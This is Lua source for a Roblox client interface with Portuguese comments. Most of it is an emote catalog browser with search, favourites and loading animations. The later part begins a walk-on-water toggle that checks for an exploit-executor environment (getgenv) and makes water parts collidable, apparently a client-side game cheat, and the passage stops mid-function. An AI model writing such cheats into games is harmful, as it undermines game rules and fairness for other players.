	-- EmoteContent termina antes do rodape; nenhum frame extra fica por cima.

	-- PESQUISA FICA FIXA NO RODAPÉ.
	local manualSearch = usarFrameManual
		and (emoteBox:FindFirstChild("TextBox") or emoteBox:FindFirstChildWhichIsA("TextBox", true))
	local search = manualSearch or Instance.new("TextBox")
	if not manualSearch then
		search.Name = "SearchEmotes"
		search.Parent = emoteBox
		search.Size = UDim2.new(0.72, 0, 0, 34)
		search.AnchorPoint = Vector2.new(0.5, 1)
		search.Position = UDim2.new(0.5, 18, 1, -10)
		search.PlaceholderText = "Procurar..."
		search.PlaceholderColor3 = COLORS.muted
		search.Text = ""
		search.ClearTextOnFocus = false
		search.TextEditable = true
		search.Selectable = true
		search.BackgroundColor3 = COLORS.search
		search.BackgroundTransparency = 0.08
		search.TextColor3 = COLORS.text
		search.TextStrokeTransparency = 1
		search.Font = Enum.Font.GothamBold
		search.TextSize = 13
		search.TextXAlignment = Enum.TextXAlignment.Center
		search.TextTruncate = Enum.TextTruncate.AtEnd
		search.ZIndex = 3
	else
		search.ZIndex = 3
		search.ClearTextOnFocus = false
		search.TextEditable = true
		search.Selectable = true
		if search.Text == "Procurar..." or search.Text == "Pesquisar Emotes..." then
			search.Text = ""
		end
		if search.PlaceholderText == "" then
			search.PlaceholderText = "Pesquisar Emotes..."
		end
	end

	if not usarFrameManual then
		local searchCorner = search:FindFirstChildOfClass("UICorner") or Instance.new("UICorner")
		searchCorner.CornerRadius = UDim.new(0, 18)
		searchCorner.Parent = search

		local searchStroke = search:FindFirstChildOfClass("UIStroke") or Instance.new("UIStroke")
		searchStroke.Parent = search
		searchStroke.Color = COLORS.searchBorder
		searchStroke.Thickness = 2

		local searchPadding = search:FindFirstChildOfClass("UIPadding") or Instance.new("UIPadding")
		searchPadding.Parent = search
		searchPadding.PaddingLeft = UDim.new(0, 20)
		searchPadding.PaddingRight = UDim.new(0, 14)
	end

	local emptyLabel = Instance.new("TextLabel")
	emptyLabel.Parent = contentFrame
	emptyLabel.Name = "EmptyMessage"
	emptyLabel.BackgroundTransparency = 1
	emptyLabel.Size = UDim2.fromScale(1, 1)
	emptyLabel.Position = UDim2.fromScale(0, 0)
	emptyLabel.Text = ""
	emptyLabel.TextColor3 = Color3.fromRGB(205, 205, 210)
	emptyLabel.Font = Enum.Font.Gotham
	emptyLabel.TextSize = 17
	emptyLabel.TextWrapped = true
	emptyLabel.TextYAlignment = Enum.TextYAlignment.Center
	emptyLabel.Visible = false
	emptyLabel.ZIndex = 5

	-- Progresso incremental: os cards entram um por vez enquanto o jogador rola.
	local loadingTrack = Instance.new("Frame")
	loadingTrack.Name = "LoadingTrack"
	loadingTrack.Parent = emoteBox
	loadingTrack.Size = UDim2.new(0.34, 0, 0, 3)
	loadingTrack.AnchorPoint = Vector2.new(0.5, 0)
	loadingTrack.Position = UDim2.new(0.5, 0, 1, -51)
	loadingTrack.BackgroundColor3 = COLORS.search
	loadingTrack.BackgroundTransparency = 0.05
	loadingTrack.BorderSizePixel = 0
	loadingTrack.Visible = false
	loadingTrack.ZIndex = 6

	local loadingTrackCorner = Instance.new("UICorner")
	loadingTrackCorner.CornerRadius = UDim.new(1, 0)
	loadingTrackCorner.Parent = loadingTrack

	local loadingFill = Instance.new("Frame")
	loadingFill.Name = "LoadingFill"
	loadingFill.Parent = loadingTrack
	loadingFill.Size = UDim2.new(0, 0, 1, 0)
	loadingFill.BackgroundColor3 = COLORS.star
	loadingFill.BorderSizePixel = 0
	loadingFill.ZIndex = 7

	local loadingFillCorner = Instance.new("UICorner")
	loadingFillCorner.CornerRadius = UDim.new(1, 0)
	loadingFillCorner.Parent = loadingFill

	local loadingPercent = Instance.new("TextLabel")
	loadingPercent.Name = "LoadingPercent"
	loadingPercent.Parent = emoteBox
	loadingPercent.Size = UDim2.fromOffset(42, 10)
	loadingPercent.AnchorPoint = Vector2.new(0, 0)
	loadingPercent.Position = UDim2.new(0.67, 6, 1, -55)
	loadingPercent.BackgroundTransparency = 1
	loadingPercent.Text = "0%"
	loadingPercent.TextColor3 = COLORS.muted
	loadingPercent.Font = Enum.Font.GothamBold
	loadingPercent.TextSize = 10
	loadingPercent.TextXAlignment = Enum.TextXAlignment.Left
	loadingPercent.Visible = false
	loadingPercent.ZIndex = 7

	local progressTween

	local function iniciarProgresso()
		randomProgressToken = (randomProgressToken or 0) + 1
		local token = randomProgressToken
		if usarFrameManual then
			return token
		end

		loadingTrack.Visible = true
		loadingPercent.Visible = true
		loadingFill.Size = UDim2.new(0, 0, 1, 0)
		loadingPercent.Text = "0%"

		return token
	end

	local function atualizarProgresso(token, valor)
		if token ~= randomProgressToken then
			return
		end
		if usarFrameManual then
			return
		end

		valor = math.clamp(valor, 0, 1)
		if progressTween then
			progressTween:Cancel()
		end

		progressTween = TweenService:Create(
			loadingFill,
			TweenInfo.new(0.08, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),
			{ Size = UDim2.new(valor, 0, 1, 0) }
		)
		progressTween:Play()
		loadingPercent.Text = string.format("%d%%", math.floor(valor * 100 + 0.5))
	end

	local function finalizarProgresso(token)
		if token ~= randomProgressToken then
			return
		end
		if usarFrameManual then
			return
		end

		atualizarProgresso(token, 1)
		task.delay(0.25, function()
			if token == randomProgressToken then
				loadingTrack.Visible = false
				loadingPercent.Visible = false
			end
		end)
	end

	local canvasUpdateQueued = false

	local function atualizarCanvas()
		if canvasUpdateQueued then
			return
		end

		canvasUpdateQueued = true
		task.defer(function()
			canvasUpdateQueued = false
			if grid.Parent then
				local margemVertical = scrollPadding.PaddingTop.Offset + scrollPadding.PaddingBottom.Offset
				scroll.CanvasSize = UDim2.fromOffset(0, grid.AbsoluteContentSize.Y + margemVertical)
			end
		end)
	end

	grid:GetPropertyChangedSignal("AbsoluteContentSize"):Connect(atualizarCanvas)

	local function limparBotoes()
		for _, filho in ipairs(scroll:GetChildren()) do
			local nome = filho.Name or ""
			local ehCard = filho ~= templateEmote
				and (filho:GetAttribute("EmoteCard") == true or nome:sub(1, 6) == "Emote_")
			if ehCard or (not templateEmote and (filho:IsA("GuiButton") or (filho:IsA("TextLabel") and filho ~= emptyLabel))) then
				filho:Destroy()
			end
		end
	end

	local function atualizarEstrela(star, id)
		star.Text = favoritos[tostring(id)] and STAR_FILLED or STAR_EMPTY
		star.TextColor3 = favoritos[tostring(id)]
			and COLORS.star
			or COLORS.muted
	end

	local function tocarEmote(nome, id)
		emoteRequestId += 1
		local meuPedido = emoteRequestId

		local char = LocalPlayer.Character or LocalPlayer.CharacterAdded:Wait()
		local hum = char:FindFirstChildOfClass("Humanoid")
		if not hum then
			return
		end

		if hum.RigType == Enum.HumanoidRigType.R6 then
			warn("Emote só funciona em R15")
			return
		end

		if currentTrack and typeof(currentTrack) == "Instance" and currentTrack:IsA("AnimationTrack") then
			currentTrack:Stop(0)
		end
		currentTrack = nil

		local idNumber = tonumber(id)
		if not idNumber then
			return
		end

		local nomeLimpo = limparNome(nome)
		local desc = hum:FindFirstChildOfClass("HumanoidDescription")
		if not desc then
			desc = Instance.new("HumanoidDescription")
			desc.Parent = hum
		end

		pcall(function()
			desc:AddEmote(nomeLimpo, idNumber)
		end)

		local ok, primeiro, segundo = pcall(function()
			return hum:PlayEmoteAndGetAnimTrackById(idNumber)
		end)

		if ok then
			local novoTrack = nil
			if typeof(primeiro) == "Instance" and primeiro:IsA("AnimationTrack") then
				novoTrack = primeiro
			elseif typeof(segundo) == "Instance" and segundo:IsA("AnimationTrack") then
				novoTrack = segundo
			end

			if meuPedido ~= emoteRequestId then
				if novoTrack then
					novoTrack:Stop(0)
				end
				return
			end

			if novoTrack then
				currentTrack = novoTrack
				return
			end
		end

		if meuPedido ~= emoteRequestId then
			return
		end

		local okNome = pcall(function()
			hum:PlayEmote(nomeLimpo)
		end)
		if not okNome then
			warn("Não conseguiu tocar:", nomeLimpo, idNumber)
		end
	end

	local pesquisarCatalogo, atualizarLista

	local function encontrarFilho(root, nomes)
		for _, nome in ipairs(nomes) do
			local encontrado = root:FindFirstChild(nome, true)
			if encontrado then
				return encontrado
			end
		end
		return nil
	end

	local function ajustarNomeDoCard(txt, nome)
		txt.Size = UDim2.new(1, -14, 0.44, -7)
		txt.Position = UDim2.new(0, 7, 0.56, 2)
		txt.Text = limparNome(nome)
		txt.TextXAlignment = Enum.TextXAlignment.Left
		txt.TextYAlignment = Enum.TextYAlignment.Bottom
		txt.TextTruncate = Enum.TextTruncate.None
		txt.TextWrapped = true
		txt.TextScaled = true

		local nameConstraint = txt:FindFirstChildOfClass("UITextSizeConstraint") or Instance.new("UITextSizeConstraint")
		nameConstraint.MinTextSize = 1
		nameConstraint.MaxTextSize = 15
		nameConstraint.Parent = txt
	end

	local function criarBotao(nome, id, ordem, animar)
		id = tonumber(id)
		if not idValido(id) then
			return
		end

		local idString = tostring(id)

		if templateEmote then
			local btn = templateEmote:Clone()
			btn.Name = "Emote_" .. idString
			btn:SetAttribute("EmoteCard", true)
			btn.Visible = true
			btn.Parent = scroll
			btn.LayoutOrder = ordem

			local img = encontrarFilho(btn, { "EmoteThumbnail", "Thumbnail", "ImageLabel" })
				or btn:FindFirstChildWhichIsA("ImageLabel", true)
			if not img then
				img = Instance.new("ImageLabel")
				img.Name = "EmoteThumbnail"
				img.Parent = btn
				img.Size = UDim2.new(1, -12, 0.62, 0)
				img.Position = UDim2.fromOffset(6, 6)
				img.BackgroundTransparency = 1
				img.ZIndex = 1
			end
			if img and img:IsA("ImageLabel") then
				img.Visible = true
				img.ImageTransparency = 0
				img.BackgroundTransparency = 1
				img.Image = "rbxthumb://type=Asset&id=" .. idString .. "&w=420&h=420"
				img.ScaleType = Enum.ScaleType.Fit
				img.ZIndex = math.max(img.ZIndex, 3)
			end

			local labels = {}
			for _, filho in ipairs(btn:GetDescendants()) do
				if filho:IsA("TextLabel") then
					table.insert(labels, filho)
				end
			end

			local txt = encontrarFilho(btn, { "EmoteName", "NameLabel", "Nome" }) or labels[1]
			if not txt then
				txt = Instance.new("TextLabel")
				txt.Name = "EmoteName"
				txt.Parent = btn
				txt.BackgroundTransparency = 1
				txt.TextColor3 = COLORS.text
				txt.Font = Enum.Font.GothamBold
			end
			if txt and txt:IsA("TextLabel") then
				txt.Visible = true
				txt.TextTransparency = 0
				txt.ZIndex = math.max(txt.ZIndex, 4)
				ajustarNomeDoCard(txt, nome)
			end

			local free = encontrarFilho(btn, { "FreeLabel", "PriceLabel", "Gratis", "Free" }) or labels[2]
			if free and free:IsA("TextLabel") then
				free.Visible = false
			end

			local hitbox = btn:IsA("GuiButton") and btn or nil
			if not hitbox then
				hitbox = Instance.new("TextButton")
				hitbox.Name = "EmoteHitbox"
				hitbox.Parent = btn
				hitbox.Size = UDim2.fromScale(1, 1)
				hitbox.BackgroundTransparency = 1
				hitbox.BorderSizePixel = 0
				hitbox.Text = ""
				hitbox.ZIndex = 0
			end

			local star = encontrarFilho(btn, { "FavoriteButton", "StarButton", "Star" })
			if not star and not usarFrameManual then
				star = Instance.new("TextButton")
				star.Name = "FavoriteButton"
				star.Parent = btn
				star.Size = UDim2.fromOffset(26, 26)
				star.Position = UDim2.new(1, -31, 0, 6)
				star.BackgroundTransparency = 1
				star.BorderSizePixel = 0
				star.TextScaled = true
				star.Font = Enum.Font.GothamBold
				star.AutoButtonColor = false
				star.ZIndex = 4
			end

			if star and star:IsA("TextButton") then
				star.Size = UDim2.fromOffset(26, 26)
				star.Position = UDim2.new(1, -31, 0, 6)
				star.AnchorPoint = Vector2.new(0, 0)
				star.BackgroundTransparency = 1
				star.BorderSizePixel = 0
				star.TextScaled = true
				star.AutoButtonColor = false
				star.ZIndex = 5
				atualizarEstrela(star, id)
				star.Activated:Connect(function()
					favoritar(nome, id)
					atualizarEstrela(star, id)
					atualizarLista()
				end)
			end

			hitbox.Activated:Connect(function()
				tocarEmote(nome, id)
			end)

			if animar then
				local entrada = Instance.new("UIScale")
				entrada.Scale = 0
				entrada.Parent = btn
				TweenService:Create(
					entrada,
					TweenInfo.new(0.22, Enum.EasingStyle.Back, Enum.EasingDirection.Out),
					{ Scale = 1 }
				):Play()
			end

			return
		end

		local btn = Instance.new("TextButton")
		btn.Name = "Emote_" .. idString
		btn.Parent = scroll
		btn.LayoutOrder = ordem
		btn.BackgroundColor3 = COLORS.card
		btn.BackgroundTransparency = 0.08
		btn.BorderSizePixel = 0
		btn.Text = ""
		btn.AutoButtonColor = true
		btn.ClipsDescendants = true
		btn.ZIndex = 1

		if animar then
			local entrada = Instance.new("UIScale")
			entrada.Scale = 0
			entrada.Parent = btn
			TweenService:Create(
				entrada,
				TweenInfo.new(0.22, Enum.EasingStyle.Back, Enum.EasingDirection.Out),
				{ Scale = 1 }
			):Play()
		end

		local btnCorner = Instance.new("UICorner")
		btnCorner.CornerRadius = UDim.new(0, 14)
		btnCorner.Parent = btn

		local cardStroke = Instance.new("UIStroke")
		cardStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
		cardStroke.Color = COLORS.cardBorder
		cardStroke.Thickness = 1
		cardStroke.Parent = btn

		btn.MouseEnter:Connect(function()
			btn.BackgroundColor3 = COLORS.cardHover
			btn.BackgroundTransparency = 0
			cardStroke.Color = COLORS.searchBorder
		end)

		btn.MouseLeave:Connect(function()
			btn.BackgroundColor3 = COLORS.card
			btn.BackgroundTransparency = 0.08
			cardStroke.Color = COLORS.cardBorder
		end)

		local img = Instance.new("ImageLabel")
		img.Name = "EmoteThumbnail"
		img.Parent = btn
		img.Size = UDim2.new(1, -18, 0.56, -5)
		img.Position = UDim2.fromOffset(9, 5)
		img.BackgroundTransparency = 1
		img.ScaleType = Enum.ScaleType.Fit
		img.Image = "rbxthumb://type=Asset&id=" .. idString .. "&w=420&h=420"
		img.ZIndex = 1

		local txt = Instance.new("TextLabel")
		txt.Name = "EmoteName"
		txt.BackgroundTransparency = 1
		txt.TextColor3 = COLORS.text
		txt.Font = Enum.Font.GothamBold
		txt.ZIndex = 2
		ajustarNomeDoCard(txt, nome)
		txt.Parent = btn

		local star = Instance.new("TextButton")
		star.Name = "FavoriteButton"
		star.Parent = btn
		star.Size = UDim2.fromOffset(26, 26)
		star.Position = UDim2.new(1, -31, 0, 6)
		star.BackgroundTransparency = 1
		star.TextScaled = true
		star.Font = Enum.Font.GothamBold
		star.AutoButtonColor = false
		star.ZIndex = 4
		atualizarEstrela(star, id)

		star.Activated:Connect(function()
			favoritar(nome, id)
			atualizarEstrela(star, id)
			atualizarLista()
		end)

		btn.Activated:Connect(function()
			tocarEmote(nome, id)
		end)
	end

	local function adicionarUnico(destino, vistos, nome, id)
		id = tonumber(id)
		if not idValido(id) then
			return
		end

		local chave = tostring(id)
		if not vistos[chave] then
			vistos[chave] = true
			table.insert(destino, { limparNome(nome), id })
		end
	end

	local function filtrarCache(lista, termos)
		local resultado = {}
		local vistos = {}

		for _, info in ipairs(lista or {}) do
			if nomeCombinaBusca(info[1], info[2], termos) then
				adicionarUnico(resultado, vistos, info[1], info[2])
			end
		end

		return resultado
	end

	local function obterCacheParcial(busca, termos)
		local melhorLista = nil
		local melhorTamanho = -1

		for consultaAnterior, lista in pairs(searchCache) do
			if consultaAnterior ~= ""
				and #consultaAnterior < #busca
				and busca:sub(1, #consultaAnterior) == consultaAnterior
				and #lista > melhorTamanho then
				melhorLista = filtrarCache(lista, termos)
				melhorTamanho = #lista
			end
		end

		return melhorLista
	end

	local function listaAtual()
		local resultado = {}
		local vistos = {}
		local busca = normalizarTexto(search.Text)
		local termosBusca = criarTermosBusca(search.Text)

		for _, info in ipairs(favoritosComoLista(busca, termosBusca)) do
			adicionarUnico(resultado, vistos, info[1], info[2])
		end

		if busca == "" then
			for _, info in ipairs(randomEmotes) do
				adicionarUnico(resultado, vistos, info[1], info[2])
			end
		else
			for _, info in ipairs(searchResults) do
				adicionarUnico(resultado, vistos, info[1], info[2])
			end
		end

		return resultado
	end

	atualizarLista = function(mensagem)
		limparBotoes()

		local lista = listaAtual()
		for ordem, info in ipairs(lista) do
			criarBotao(info[1], info[2], ordem)
		end

		emptyLabel.Text = mensagem or ""
		emptyLabel.Visible = #lista == 0 and mensagem ~= nil
		atualizarCanvas()
	end

	local function adicionarNovosEmotesGradualmente(token)
		local lista = listaAtual()
		local existentes = {}
		local maiorOrdem = 0

		for _, filho in ipairs(scroll:GetChildren()) do
			local nome = filho.Name or ""
			if filho ~= templateEmote
				and (filho:GetAttribute("EmoteCard") == true or nome:sub(1, 6) == "Emote_") then
				existentes[filho.Name] = true
				maiorOrdem = math.max(maiorOrdem, filho.LayoutOrder or 0)
			end
		end

		local novos = {}
		for _, info in ipairs(lista) do
			local id = tonumber(info[2])
			local nomeBotao = id and ("Emote_" .. tostring(id))
			if nomeBotao and not existentes[nomeBotao] then
				table.insert(novos, info)
			end
		end

		if #novos == 0 then
			finalizarProgresso(token)
			atualizarCanvas()
			return
		end

		for indice, info in ipairs(novos) do
			maiorOrdem += 1
			criarBotao(info[1], info[2], maiorOrdem, true)
			atualizarProgresso(token, indice / #novos)
			if indice % 6 == 0 or indice == #novos then
				atualizarCanvas()
			end
			task.wait(0.025)
		end

		finalizarProgresso(token)
	end

	local function obterCatalogo(texto, limite)
		local limiteSolicitado = tonumber(limite) or 30
		local chaveCache = normalizarTexto(texto) .. "|" .. tostring(limiteSolicitado)
		if catalogCache[chaveCache] ~= nil then
			return catalogCache[chaveCache]
		end

		local ok, paginas = pcall(function()
			local params = CatalogSearchParams.new()
			params.SearchKeyword = texto or ""
			params.AssetTypes = { Enum.AvatarAssetType.EmoteAnimation }
			params.SortType = Enum.CatalogSortType.Relevance
			-- O SearchCatalog aceita no máximo 30 itens por página.
			params.Limit = math.min(30, math.max(10, tonumber(limite) or 30))
			return AvatarEditorService:SearchCatalog(params)
		end)

		if not ok or not paginas then
			return {}
		end

		local resultado = {}
		local vistos = {}
		local paginasLidas = 0

		while #resultado < limiteSolicitado and paginasLidas < 3 do
			local okPagina, pagina = pcall(function()
				return paginas:GetCurrentPage()
			end)
			if not okPagina or type(pagina) ~= "table" then
				break
			end

			for _, item in ipairs(pagina) do
				if item and item.Name and item.Id then
					adicionarUnico(resultado, vistos, item.Name, item.Id)
				end
			end
			paginasLidas += 1

			if #resultado >= limiteSolicitado then
				break
			end

			local okFinished, terminou = pcall(function()
				return paginas.IsFinished
			end)
			if not okFinished or terminou then
				break
			end

			local avancou = pcall(function()
				paginas:AdvanceToNextPageAsync()
			end)
			if not avancou then
				break
			end
		end

		catalogCache[chaveCache] = resultado
		table.insert(catalogCacheOrder, chaveCache)
		if #catalogCacheOrder > CATALOG_CACHE_LIMIT then
			local chaveAntiga = table.remove(catalogCacheOrder, 1)
			catalogCache[chaveAntiga] = nil
		end
		return resultado
	end

	local function embaralhar(lista)
		for i = #lista, 2, -1 do
			local j = random:NextInteger(1, i)
			lista[i], lista[j] = lista[j], lista[i]
		end
		return lista
	end

	local function carregarAleatorios(quantidade)
		if randomLoading or randomFetchFailed or #randomEmotes >= quantidade then
			return false, nil
		end

		randomLoading = true
		local progressToken = iniciarProgresso()
		atualizarProgresso(progressToken, 0.08)
		local antes = #randomEmotes
		local necessarios = math.max(1, quantidade - antes)
		local metaCandidatos = necessarios + #favoritosComoLista("") + 10
		local limiteCatalogo = math.min(100, math.max(30, metaCandidatos * 2))
		local candidatos = {}
		local candidatosVistos = {}
		local termos = {}

		for _, termo in ipairs(RANDOM_SEARCH_TERMS) do
			table.insert(termos, termo)
		end
		embaralhar(termos)

		for _, termo in ipairs(termos) do
			for _, info in ipairs(obterCatalogo(termo, limiteCatalogo)) do
				adicionarUnico(candidatos, candidatosVistos, info[1], info[2])
			end
			atualizarProgresso(progressToken, math.min(0.55, 0.08 + (#candidatos / math.max(1, metaCandidatos)) * 0.47))

			if #candidatos >= metaCandidatos then
				break
			end
		end

		embaralhar(candidatos)

		local vistos = {}
		for id in pairs(favoritos) do
			vistos[id] = true
		end
		for _, info in ipairs(randomEmotes) do
			vistos[tostring(info[2])] = true
		end

		for _, info in ipairs(candidatos) do
			if #randomEmotes >= quantidade then
				break
			end
			adicionarUnico(randomEmotes, vistos, info[1], info[2])
			atualizarProgresso(
				progressToken,
				0.55 + (math.min(1, #randomEmotes / math.max(1, quantidade)) * 0.1)
			)
		end

		if #randomEmotes == antes then
			randomFetchFailed = true
		end
		randomLoading = false
		return true, progressToken
	end

	pesquisarCatalogo = function(texto, forcar)
		local busca = normalizarTexto(texto)

		if not forcar and lastRenderedQuery == busca then
			return
		end

		searchVersion += 1
		local minhaVersao = searchVersion
		local minhaBusca = busca
		lastRenderedQuery = busca

		if busca == "" then
			searchResults = {}
			local quantidadeInicial = math.max(0, INITIAL_EMOTE_COUNT - #favoritosComoLista(""))
			atualizarLista()
			task.spawn(function()
				local carregou, progressToken = carregarAleatorios(quantidadeInicial)
				if carregou then
					if normalizarTexto(search.Text) == "" then
						adicionarNovosEmotesGradualmente(progressToken)
					else
						finalizarProgresso(progressToken)
					end
				end
			end)
			return
		end

		local termosBusca = criarTermosBusca(busca)
		local cache = searchCache[busca]
		if cache then
			searchResults = cache
			atualizarLista()
			if not forcar then
				return
			end
		else
			local cacheParcial = obterCacheParcial(busca, termosBusca)
			searchResults = cacheParcial or {}
			atualizarLista(cacheParcial and nil or "Pesquisando emotes...")
		end

		task.spawn(function()
			local resultado = {}
			local vistos = {}

			for _, termo in ipairs(termosBusca) do
				if minhaVersao ~= searchVersion or minhaBusca ~= normalizarTexto(search.Text) then
					return
				end

				for _, info in ipairs(obterCatalogo(termo, SEARCH_QUERY_LIMIT)) do
					adicionarUnico(resultado, vistos, info[1], info[2])
					if #resultado >= SEARCH_RESULTS_LIMIT then
						break
					end
				end
				if #resultado >= SEARCH_RESULTS_LIMIT then
					break
				end
			end

			-- Guarda consultas anteriores mesmo quando o usuário já digitou outra letra.
			-- Isso permite filtrar progressivamente sem apagar a lista a cada tecla.
			searchCache[busca] = resultado

			if minhaVersao ~= searchVersion or minhaBusca ~= normalizarTexto(search.Text) then
				return
			end

			searchResults = resultado
			if #resultado == 0 and #favoritosComoLista(busca, termosBusca) == 0 then
				atualizarLista("Nenhum emote encontrado.")
			else
				atualizarLista()
			end
		end)
	end

	-- Carrega os emotes equipados do jogador como favoritos iniciais.
	local function carregarEmotesDoPlayer()
		local ok, desc = pcall(function()
			return Players:GetHumanoidDescriptionFromUserId(LocalPlayer.UserId)
		end)

		if ok and desc then
			local okEmotes, emotesDoJogador = pcall(function()
				return desc:GetEmotes()
			end)

			if okEmotes and type(emotesDoJogador) == "table" then
				for nome, ids in pairs(emotesDoJogador) do
					if type(ids) == "table" then
						for _, id in ipairs(ids) do
							local numero = tonumber(id)
							if idValido(numero) and not favoritos[tostring(numero)] then
								favoritos[tostring(numero)] = { limparNome(nome), numero }
							end
						end
					else
						local numero = tonumber(ids)
						if idValido(numero) and not favoritos[tostring(numero)] then
							favoritos[tostring(numero)] = { limparNome(nome), numero }
						end
					end
				end
				salvarFavoritos()
			end
		end

		pesquisarCatalogo(search.Text)
	end

	favButton.Activated:Connect(function()
		-- A estrela não troca de aba: ela leva aos favoritos, que ficam no topo da lista.
		scroll.CanvasPosition = Vector2.new(0, 0)
	end)

	closeButton.Activated:Connect(function()
		emoteBox.Visible = false
	end)

	local debounceVersion = 0
	search:GetPropertyChangedSignal("Text"):Connect(function()
		debounceVersion += 1
		local minhaVersao = debounceVersion

		task.delay(0.15, function()
			if minhaVersao == debounceVersion then
				pesquisarCatalogo(search.Text)
			end
		end)
	end)

	scroll:GetPropertyChangedSignal("CanvasPosition"):Connect(function()
		local fim = scroll.CanvasPosition.Y + scroll.AbsoluteSize.Y
		if fim >= scroll.AbsoluteCanvasSize.Y - 100
			and normalizarTexto(search.Text) == ""
			and not randomLoading
			and not randomLoadQueued then
			randomLoadQueued = true
			task.spawn(function()
				local quantidadeAtual = math.max(#randomEmotes, INITIAL_EMOTE_COUNT - #favoritosComoLista(""))
				local carregou, progressToken = carregarAleatorios(quantidadeAtual + RANDOM_BATCH_SIZE)
				if carregou then
					if normalizarTexto(search.Text) == "" then
						adicionarNovosEmotesGradualmente(progressToken)
					else
						finalizarProgresso(progressToken)
					end
				end
				randomLoadQueued = false
			end)
		end
	end)

	local function alternarPainel()
		emoteBox.Visible = not emoteBox.Visible
		if emoteBox.Visible then
			pesquisarCatalogo(search.Text)
		end
	end

	button.Executar.Event:Connect(alternarPainel)


	-- ARRASTAR O PAINEL PELO TOPO
	do
		local dragDetector = Instance.new("UIDragDetector")
		dragDetector.DragStyle = Enum.UIDragDetectorDragStyle.TranslatePlane
		dragDetector.ResponseStyle = Enum.UIDragDetectorResponseStyle.CustomOffset
		dragDetector.Parent = topBar

		local inicioArraste
		local posicaoInicial

		local function posicionarPainel(posicao, deslocamento)
			local tela = gui.AbsoluteSize
			if tela.X <= 0 or tela.Y <= 0 then
				return
			end

			local tamanho = emoteBox.AbsoluteSize
			local ancora = emoteBox.AnchorPoint
			local minX = tamanho.X * ancora.X
			local minY = tamanho.Y * ancora.Y
			local x = math.clamp(
				posicao.X.Scale * tela.X + posicao.X.Offset + deslocamento.X,
				minX,
				minX + math.max(0, tela.X - tamanho.X)
			)
			local y = math.clamp(
				posicao.Y.Scale * tela.Y + posicao.Y.Offset + deslocamento.Y,
				minY,
				minY + math.max(0, tela.Y - tamanho.Y)
			)

			emoteBox.Position = UDim2.fromScale(x / tela.X, y / tela.Y)
		end

		dragDetector.DragStart:Connect(function(posicao)
			inicioArraste = posicao
			posicaoInicial = emoteBox.Position
		end)

		dragDetector.DragContinue:Connect(function(posicao)
			if inicioArraste and emoteBox.Visible then
				posicionarPainel(posicaoInicial, posicao - inicioArraste)
			end
		end)

		dragDetector.DragEnd:Connect(function()
			inicioArraste = nil
		end)

		emoteBox:GetPropertyChangedSignal("Visible"):Connect(function()
			inicioArraste = nil
		end)

		local function ajustarLimites()
			if emoteBox.Parent then
				posicionarPainel(emoteBox.Position, Vector2.zero)
			end
		end

		emoteBox:GetPropertyChangedSignal("AbsoluteSize"):Connect(ajustarLimites)
		local telaConnection = gui:GetPropertyChangedSignal("AbsoluteSize"):Connect(function()
			task.defer(ajustarLimites)
		end)
		emoteBox.Destroying:Once(function()
			telaConnection:Disconnect()
		end)
	end

	task.spawn(carregarEmotesDoPlayer)

end
local function XYDMSUK_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Movimento.Acoes.CmdAndarAgua.AcaoAndarAgua
    local script = Instance.new("LocalScript")
    script.Name = "AcaoAndarAgua"
    script.Parent = Converted["_CmdAndarAgua"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	-- LocalScript para ficar dentro de waterButton.
	-- O botao ativa/desativa o andar na agua e o keybutton define um atalho.

	local Players = game:GetService("Players")
	local RunService = game:GetService("RunService")
	local UserInputService = game:GetService("UserInputService")

	local button = script.Parent
	local player = assert(Players.LocalPlayer, "Execute no cliente Roblox")
	local env = type(getgenv) == "function" and getgenv() or _G

	if type(env.RoVibesWaterPanel) == "table" and type(env.RoVibesWaterPanel.Shutdown) == "function" then
		pcall(env.RoVibesWaterPanel.Shutdown)
		env.RoVibesWaterPanel = nil
	end



	local CONFIG = {
		WaterTile = 4,
		WaterInterval = 0.2,
		WaterRadius = 32,
		WaterDepth = 36,
		WaterHeight = 20,
		MaxWaterTiles = 128,
	}

	local state = {
		alive = true,
		active = false,
		featureConns = {},
		uiConns = {},
		tiles = {},
		changedParts = setmetatable({}, { __mode = "k" }),
		waterClock = 0,
	}


	local originalColor = button.BackgroundColor3
	local activeColor = Color3.fromRGB(0, 170, 0)
	local activeState = env.RoVibesWaterActive == true

	local function connectTo(bucket, signal, callback)
		local connection = signal:Connect(callback)
		bucket[#bucket + 1] = connection
		return connection
	end

	local function disconnectBucket(bucket)
		for _, connection in ipairs(bucket) do
			pcall(function()
				connection:Disconnect()
			end)
		end
		table.clear(bucket)
	end

	local function disconnectFeatures()
		disconnectBucket(state.featureConns)
	end

	local function scanWaterPart(part)
		if not state.active or not part:IsA("BasePart") then
			return
		end
		if part.CanCollide == false
			and part.Transparency < 0.98
			and part.Name:lower():find("water", 1, true)
			and state.changedParts[part] == nil then
			state.changedParts[part] = part.CanCollide
			part.CanCollide = true
		end
	end

	local function waterStep()
		local character = player.Character
		local rootPart = character and character:FindFirstChild("HumanoidRootPart")
		if not rootPart then
			return
		end

		local position = rootPart.Position
		local region = Region3.new(
			Vector3.new(position.X - CONFIG.WaterRadius, position.Y - CONFIG.WaterDepth, position.Z - CONFIG.WaterRadius),
			Vector3.new(position.X + CONFIG.WaterRadius, position.Y + CONFIG.WaterHeight, position.Z + CONFIG.WaterRadius)
		):ExpandToGrid(CONFIG.WaterTile)
		local ok, materials, occupancy = pcall(function()
			return workspace.Terrain:ReadVoxels(region, CONFIG.WaterTile)
		end)
		if not ok or not materials or not materials[1] or not materials[1][1] then
			return
		end

		local base = region.CFrame.Position - region.Size / 2
		local surfaces = {}
		for x = 1, #materials do
			for z = 1, #materials[x][1] do
				for y = #materials[x], 1, -1 do
					local material = materials[x][y][z]
					if material == Enum.Material.Water and occupancy[x][y][z] > 0.05 then
						if y == #materials[x] or materials[x][y + 1][z] == Enum.Material.Air then
							local px = base.X + (x - 0.5) * CONFIG.WaterTile
							local pz = base.Z + (z - 0.5) * CONFIG.WaterTile
							surfaces[#surfaces + 1] = {
								x = px,
								z = pz,
								y = base.Y + (y - 1) * CONFIG.WaterTile + occupancy[x][y][z] * CONFIG.WaterTile,
								distance = (px - position.X) ^ 2 + (pz - position.Z) ^ 2,
							}
						end
						break
					elseif material ~= Enum.Material.Air then
						break
					end
				end
			end
		end

		table.sort(surfaces, function(a, b)
			return a.distance < b.distance
